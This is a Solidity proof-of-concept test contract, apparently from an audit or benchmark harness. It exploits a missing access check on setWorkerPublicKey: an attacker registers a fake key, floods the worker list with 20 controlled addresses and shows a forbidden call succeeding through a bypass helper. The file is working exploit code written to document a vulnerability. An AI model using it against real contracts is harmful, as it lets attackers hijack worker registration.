// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_467_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC4);
        bytes memory fakeKey = hex"deadbeefcafebabe";

        // Step 1: attacker registers as a worker with no access control
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(fakeKey);

        // Step 2: flood the worker list with attacker-controlled addresses
        for (uint256 i = 0; i < 20; i++) {
            address a = address(uint160(0xBEEF0000 + i));
            vm.prank(a);
            blueprint.setWorkerPublicKey(abi.encodePacked(i));
        }

        // Step 3: verify attacker addresses dominate the worker list
        address[] memory workers = blueprint.getWorkerAddresses();
        uint256 attackerCount = 0;
        for (uint256 i = 0; i < workers.length; i++) {
            uint160 w = uint160(workers[i]);
            if (workers[i] == attacker || (w >= 0xBEEF0000 && w < 0xBEEF0100)) {
                attackerCount++;
            }
        }
        assertTrue(attackerCount >= 21, "flooding failed");

        // Step 4: demonstrate the forbidden call succeeds via _bypass
        bytes memory data = abi.encodeWithSignature("setWorkerPublicKey(bytes)", hex"1234");
        bool ok = _bypass("nonWhitelistedSetsWorkerKey", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
